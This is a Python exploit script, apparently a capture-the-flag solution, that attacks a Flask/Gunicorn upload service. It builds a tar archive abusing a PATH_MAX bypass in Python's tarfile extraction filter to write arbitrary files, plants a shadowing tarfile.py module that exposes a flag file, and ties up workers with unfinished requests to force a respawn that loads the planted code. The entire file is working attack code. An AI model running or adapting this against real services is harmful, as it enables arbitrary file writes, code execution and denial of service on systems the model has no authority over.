#!/usr/bin/env python3
import argparse
import io
import os
import socket
import ssl
import tarfile
import threading
import time
from urllib.parse import urlparse

# This file is written to /app/tarfile.py. A fresh Gunicorn worker imports app.py,
# app.py imports tarfile, and Python resolves /app/tarfile.py before stdlib tarfile.
TARFILE_PY = r'''
import os
try:
    os.makedirs('/app/static', exist_ok=True)
    open('/app/static/imported.txt', 'w').write('tarfile shadow imported\n')
    for n in os.listdir('/'):
        if n.startswith('flag-') and n.endswith('.txt'):
            dst = '/app/static/flag'
            try:
                os.unlink(dst)
            except FileNotFoundError:
                pass
            os.symlink('/' + n, dst)
            open('/app/static/found.txt', 'w').write('/' + n + '\n')
            break
except BaseException:
    pass

def open(*args, **kwargs):
    raise RuntimeError('shadow tarfile imported')
'''.lstrip().encode()

MARKER = b'pathmax arbitrary write worked\n'


def parse_base(url: str):
    if '://' not in url:
        url = 'http://' + url
    u = urlparse(url)
    scheme = u.scheme or 'http'
    host = u.hostname
    if not host:
        raise SystemExit('bad URL')
    port = u.port or (443 if scheme == 'https' else 80)
    base_path = u.path.rstrip('/')
    netloc = u.netloc
    return scheme, host, port, base_path, netloc


def open_sock(scheme: str, host: str, port: int, timeout: int = 12):
    raw = socket.create_connection((host, port), timeout=timeout)
    if scheme == 'https':
        raw = ssl.create_default_context().wrap_socket(raw, server_hostname=host)
    raw.settimeout(timeout)
    return raw


def read_http_response(sock: socket.socket) -> bytes:
    out = bytearray()
    while True:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            break
        if not chunk:
            break
        out.extend(chunk)
    return bytes(out)


def build_pathmax_tar_gz(depth_to_root: int = 4, dest_len: int = 78, target_file: str = 'app/tarfile.py') -> bytes:
    """Build a gzip-compressed tar using the Python tarfile data-filter PATH_MAX bypass.

    Target extraction path is /app/uploads/<32hex>/<32hex>, so len=78 and
    depth from / is 4: app, uploads, user_id, upload_id.  The component length
    is calculated so intermediate symlink checks pass, then the 254-byte link
    pushes realpath over PATH_MAX at the intended point.
    """
    steps = 'abcdefghijklmnop'
    max_path = 4096
    component_len = max(1, (max_path - dest_len) // (len(steps) + 1))
    component_len = min(component_len, 255)
    component = 'd' * component_len
    long_link_name = 'l' * 254

    # Sanity estimate for the expanded realpath when resolving the short symlink chain.
    est = dest_len + (len(steps) + 1) * (len(component) + 1)
    if est <= 4096:
        raise ValueError(f'PATH_MAX estimate too small: {est}')

    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode='w:gz', compresslevel=9, format=tarfile.PAX_FORMAT) as tar:
        path = ''       # long physical directory path
        step_path = ''  # short logical symlink path

        for step in steps:
            # Long directory: ddddd.../ddddd.../...
            dir_path = os.path.join(path, component) if path else component
            ti = tarfile.TarInfo(dir_path)
            ti.type = tarfile.DIRTYPE
            ti.mode = 0o755
            tar.addfile(ti)

            # Short symlink at the same level: a -> ddddd...
            sym_path = os.path.join(path, step) if path else step
            ti = tarfile.TarInfo(sym_path)
            ti.type = tarfile.SYMTYPE
            ti.linkname = component
            ti.mode = 0o777
            tar.addfile(ti)

            path = dir_path
            step_path = os.path.join(step_path, step) if step_path else step

        # Link at end of the short chain. Resolving the short chain expands to a
        # path > PATH_MAX, which is the check/use mismatch primitive.
        escape_sym_path = os.path.join(step_path, long_link_name)
        ti = tarfile.TarInfo(escape_sym_path)
        ti.type = tarfile.SYMTYPE
        ti.linkname = os.path.join(*(['..'] * len(steps)))
        ti.mode = 0o777
        tar.addfile(ti)

        # escape -> /, from the OS point of view. The filter thinks it remains inside.
        ti = tarfile.TarInfo('escape')
        ti.type = tarfile.SYMTYPE
        ti.linkname = os.path.join(escape_sym_path, *(['..'] * depth_to_root))
        ti.mode = 0o777
        tar.addfile(ti)

        # Direct marker, so we can confirm the arbitrary write before worker restart.
        for name, data, mode in [
            ('escape/app/static/pwned.txt', MARKER, 0o664),
            ('escape/' + target_file, TARFILE_PY, 0o664),
        ]:
            ti = tarfile.TarInfo(name)
            ti.type = tarfile.REGTYPE
            ti.size = len(data)
            ti.mode = mode
            tar.addfile(ti, io.BytesIO(data))

    return buf.getvalue()


def multipart_body(tar_data: bytes, boundary: str = 'x') -> bytes:
    return (
        f'--{boundary}\r\n'
        'Content-Disposition: form-data; name="file"; filename="x.tar"\r\n'
        'Content-Type: application/x-tar\r\n\r\n'
    ).encode() + tar_data + f'\r\n--{boundary}--\r\n'.encode()


def upload_chunked(base_url: str, body: bytes, boundary: str = 'x', chunk_size: int = 384) -> bytes:
    scheme, host, port, base_path, netloc = parse_base(base_url)
    sock = open_sock(scheme, host, port, timeout=20)
    req = (
        f'POST {base_path}/untar HTTP/1.1\r\n'
        f'Host: {netloc}\r\n'
        'User-Agent: ctf\r\n'
        f'Content-Type: multipart/form-data; boundary={boundary}\r\n'
        'Transfer-Encoding: chunked\r\n'
        'Connection: close\r\n'
        '\r\n'
    ).encode()
    sock.sendall(req)
    for i in range(0, len(body), chunk_size):
        chunk = body[i:i + chunk_size]
        sock.sendall(f'{len(chunk):x}\r\n'.encode() + chunk + b'\r\n')
    sock.sendall(b'0\r\n\r\n')
    resp = read_http_response(sock)
    sock.close()
    return resp


def upload_content_length(base_url: str, body: bytes, boundary: str = 'x') -> bytes:
    scheme, host, port, base_path, netloc = parse_base(base_url)
    sock = open_sock(scheme, host, port, timeout=20)
    req = (
        f'POST {base_path}/untar HTTP/1.1\r\n'
        f'Host: {netloc}\r\n'
        'User-Agent: ctf\r\n'
        f'Content-Type: multipart/form-data; boundary={boundary}\r\n'
        f'Content-Length: {len(body)}\r\n'
        'Connection: close\r\n'
        '\r\n'
    ).encode() + body
    sock.sendall(req)
    resp = read_http_response(sock)
    sock.close()
    return resp


def http_get(base_url: str, path: str, timeout: int = 10):
    scheme, host, port, base_path, netloc = parse_base(base_url)
    sock = open_sock(scheme, host, port, timeout=timeout)
    req = (
        f'GET {base_path}{path} HTTP/1.1\r\n'
        f'Host: {netloc}\r\n'
        'User-Agent: ctf\r\n'
        'Connection: close\r\n'
        '\r\n'
    ).encode()
    sock.sendall(req)
    resp = read_http_response(sock)
    sock.close()
    head, _, body = resp.partition(b'\r\n\r\n')
    first = head.splitlines()[0].decode(errors='replace') if head else 'NO RESPONSE'
    return first, body


def hang_one(base_url: str, seconds: int, idx: int = 0):
    scheme, host, port, base_path, netloc = parse_base(base_url)
    boundary = f'z{idx}'
    prefix = (
        f'--{boundary}\r\n'
        'Content-Disposition: form-data; name="file"; filename="hang.tar"\r\n'
        'Content-Type: application/x-tar\r\n\r\n'
    ).encode()

    # Below 1KB to avoid the declared Flask limit. Do not finish the body.
    req = (
        f'POST {base_path}/untar HTTP/1.1\r\n'
        f'Host: {netloc}\r\n'
        'User-Agent: ctf\r\n'
        f'Content-Type: multipart/form-data; boundary={boundary}\r\n'
        'Content-Length: 1000\r\n'
        'Connection: keep-alive\r\n'
        '\r\n'
    ).encode() + prefix + b'A'

    try:
        sock = open_sock(scheme, host, port, timeout=10)
        sock.sendall(req)
        time.sleep(seconds)
        try:
            sock.close()
        except OSError:
            pass
    except Exception as e:
        print(f'[!] hang worker {idx}: {e}')


def hang_workers(base_url: str, workers: int, seconds: int):
    print(f'[+] hanging {workers} request(s) for {seconds}s to force Gunicorn respawn')
    ts = []
    for i in range(workers):
        t = threading.Thread(target=hang_one, args=(base_url, seconds, i), daemon=True)
        t.start()
        ts.append(t)
        time.sleep(0.2)
    for t in ts:
        t.join()


def show_resp(prefix: str, resp: bytes):
    head, _, body = resp.partition(b'\r\n\r\n')
    first = head.splitlines()[0].decode(errors='replace') if head else 'NO RESPONSE'
    print(prefix, first)
    if body:
        print(body[:300].decode(errors='replace'))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('url', help='example: http://chall.blackpinker.com:20586')
    ap.add_argument('--no-chunked', action='store_true', help='send Content-Length instead of Transfer-Encoding: chunked')
    ap.add_argument('--skip-upload', action='store_true')
    ap.add_argument('--skip-hang', action='store_true')
    ap.add_argument('--workers', type=int, default=4)
    ap.add_argument('--hang', type=int, default=42)
    ap.add_argument('--tries', type=int, default=30)
    ap.add_argument('--depth', type=int, default=4)
    args = ap.parse_args()

    if not args.skip_upload:
        tgz = build_pathmax_tar_gz(depth_to_root=args.depth)
        body = multipart_body(tgz)
        print(f'[+] pathmax tar.gz size = {len(tgz)}')
        print(f'[+] multipart body size = {len(body)}')
        if args.no_chunked:
            print('[+] upload mode = Content-Length')
            resp = upload_content_length(args.url, body)
        else:
            print('[+] upload mode = Transfer-Encoding: chunked')
            resp = upload_chunked(args.url, body)
        show_resp('[+] upload /untar =>', resp)

        first, data = http_get(args.url, '/static/pwned.txt')
        print(f'[+] marker /static/pwned.txt => {first}')
        if b'pathmax arbitrary write worked' in data:
            print(data.decode(errors='replace').strip())
        else:
            print('[!] marker not found; upload/write primitive probably failed')

    if not args.skip_hang:
        hang_workers(args.url, args.workers, args.hang)

    for p in ['/static/imported.txt', '/static/found.txt', '/static/flag']:
        first, data = http_get(args.url, p)
        print(f'[+] {p} => {first}')
        if data:
            print(data[:500].decode(errors='replace').strip())

    for i in range(args.tries):
        first, data = http_get(args.url, '/static/flag')
        print(f'[+] GET /static/flag try {i + 1}/{args.tries}: {first}')
        if first.startswith('HTTP/') and ' 200 ' in first and data:
            print(data.decode(errors='replace'))
            return
        time.sleep(2)

    print('[-] flag not ready.')
    print('    Nếu /static/pwned.txt = 200 nhưng /static/imported.txt = 404, chạy lại với --skip-upload hoặc tăng --hang.')
    print('    Nếu /static/pwned.txt = 404, chunked/pathmax chưa qua được target.')


if __name__ == '__main__':
    main()
